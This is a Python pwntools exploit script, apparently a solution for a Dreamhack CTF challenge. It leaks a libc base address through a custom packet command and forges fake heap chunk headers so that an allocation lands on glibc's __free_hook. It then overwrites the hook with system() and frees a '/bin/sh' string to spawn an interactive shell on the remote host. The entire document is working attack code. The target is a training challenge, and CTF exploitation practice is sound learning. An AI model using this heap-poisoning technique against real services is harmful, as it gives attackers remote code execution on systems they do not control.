from pwn import *

context.log_level = 'debug'
HOST, PORT = 'host3.dreamhack.games', 13117
SIG = b'Merry_Christmas!'

STDERR_OFF   = 0x3ec680   # _IO_2_1_stderr_
SYSTEM_OFF   = 0x4f420
FREE_HOOK_OFF = 0x3ed8e8

def pkt(cmd, datalen=0, seq=0):
    return SIG + p8(0) + p8(cmd) + p16(seq, endian='big') + p16(datalen, endian='big') + p16(0, endian='big')

def write_name(conn, data, datalen=0, delay=0.5):
    conn.send(pkt(4, datalen))
    conn.sendline(data)
    time.sleep(delay)

def read_name(conn, delay=0.5):
    conn.send(pkt(5))
    time.sleep(delay)

# --- Step 1: leak libc base via cmd=1 ---
p = remote(HOST, PORT)
p.send(pkt(1))
p.recvuntil(b'stderr addr: 0x')
libc_base = int(p.recvn(12), 16) - STDERR_OFF
log.info(f'libc_base = {hex(libc_base)}')
p.close()

system    = libc_base + SYSTEM_OFF
free_hook = libc_base + FREE_HOOK_OFF


# --- Step 2: fresh connection, enter interactive mode ---
p = remote(HOST, PORT)
p.send(pkt(2))
time.sleep(0.5)

# seed + free a chunk, then reuse it to plant fake chunk headers that poison free_hook
write_name(p, b'a')
read_name(p)

fake_chunks = (
    b'\x00' * 0x10 +
    p64(0x0) + p64(0x31) +            # fake chunk #1 header (size 0x31)
    p64(free_hook - 0x8) +            # fd -> lands the next alloc on free_hook
    p64(0x0) + b'\x00' * 0x10 +
    p64(0x0) + p64(0x21)              # fake chunk #2 header (size 0x21)
)
write_name(p, fake_chunks, delay=1)
read_name(p)

# allocate onto free_hook and overwrite it with system(); username becomes the arg
write_name(p, b'/bin/sh\x00' + p64(system), datalen=0x40 - 1, delay=1)

# free(username) -> free_hook(username) -> system("/bin/sh")
read_name(p)

p.interactive()